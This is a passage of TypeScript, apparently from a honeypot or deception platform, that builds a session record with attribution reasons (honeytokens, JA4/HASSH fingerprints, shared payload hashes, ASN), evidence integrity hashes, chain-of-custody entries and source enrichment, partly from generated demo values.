  if (s.tags.includes('honeytoken-used'))
    reasons.push({
      kind: 'honeytoken',
      strength: 0.98,
      detail: 'Used a honey credential that was handed to another source of this actor.',
    });
  if (s.actor && artifactRefs.length > 0 && artifactRefs[0])
    reasons.push({
      kind: 'artifact',
      strength: 0.85,
      detail: `Payload ${artifactRefs[0].sha256.slice(0, 12)}… also seen in other sessions of ${s.actor.name}.`,
    });
  if (s.actor && s.fingerprints.ja4)
    reasons.push({
      kind: 'fingerprint',
      strength: 0.6,
      detail: `JA4 ${s.fingerprints.ja4} shared with ${s.actor.name}.`,
    });
  if (s.actor && s.fingerprints.hassh)
    reasons.push({
      kind: 'fingerprint',
      strength: 0.55,
      detail: `HASSH ${s.fingerprints.hassh.slice(0, 12)}… shared with ${s.actor.name}.`,
    });
  if (s.actor)
    reasons.push({
      kind: 'behaviour',
      strength: 0.45,
      detail: 'Same request sequence and timing as earlier sessions of this actor.',
    });
  if (s.actor)
    reasons.push({
      kind: 'infrastructure',
      strength: 0.3,
      detail: `Source in AS${s.source.asn} (${s.source.asOrg}), used by this actor before.`,
    });
  const fingerprints: { kind: string; value: string }[] = [];
  if (s.fingerprints.ja3) fingerprints.push({ kind: 'JA3', value: s.fingerprints.ja3 });
  if (s.fingerprints.ja4) fingerprints.push({ kind: 'JA4', value: s.fingerprints.ja4 });
  if (s.fingerprints.hassh) fingerprints.push({ kind: 'HASSH', value: s.fingerprints.hassh });
  if (s.fingerprints.userAgent)
    fingerprints.push({
      kind: s.protocol === 'ssh' ? 'SSH client' : 'User agent',
      value: s.fingerprints.userAgent,
    });
  fingerprints.push({
    kind: 'TCP',
    value: `win=${rng.pick([64240, 29200, 65535, 1024])};mss=1460;ws=${rng.int(0, 8)};opts=mss,sok,ts,nop,ws`,
  });

  const alert = alertFor(ds, s);
  return {
    session: s,
    transactions,
    credentials: creds,
    artifacts: artifactIdx
      .map((i) => artifacts.artifact(i))
      .filter((a): a is Artifact => a !== null),
    alerts: alert ? [alert] : [],
    terminal,
    evidence: {
      pcap: { ...pcapRef, uri: pcapUri },
      tlsKeys,
      integrity: [
        { label: 'Packet capture', algorithm: 'sha256', value: pcapRef.sha256 },
        ...(tlsKeys
          ? [{ label: 'TLS key log', algorithm: 'sha256' as const, value: tlsKeys.sha256 }]
          : []),
        { label: 'Session record (events)', algorithm: 'sha256', value: recordHash },
      ],
      custody: [
        {
          at: new Date(endedAt + 2_000).toISOString(),
          by: 'recorder',
          action: 'Capture closed and hashed',
        },
        {
          at: new Date(endedAt + 65_000).toISOString(),
          by: 'pipeline',
          action: 'Events normalised, enriched and sealed',
        },
      ],
    },
    attribution: {
      actor: s.actor,
      sourceClass: s.sourceClass,
      reasons,
      fingerprints,
      tools: s.tool ? [s.tool] : [],
      vulns: s.vulns,
      techniques: s.techniques,
      enrichment: {
        reverseDns: s.source.hostname,
        hosting: as?.hosting ?? (s.decoy.exposure === 'internal' ? 'Internal host' : 'Unknown'),
        proxy: /proxy|residential/i.test(s.source.asOrg),
        tor: false,
        reputation:
          s.sourceClass === 'research_scanner'
            ? 'Known research scanner'
            : s.sourceClass === 'own_tooling'
              ? 'Declared internal tooling'
              : s.actor
                ? `Attributed (${Math.round(s.actor.confidence * 100)} % confidence)`
                : 'No prior reports',
      },
    },
  };
}
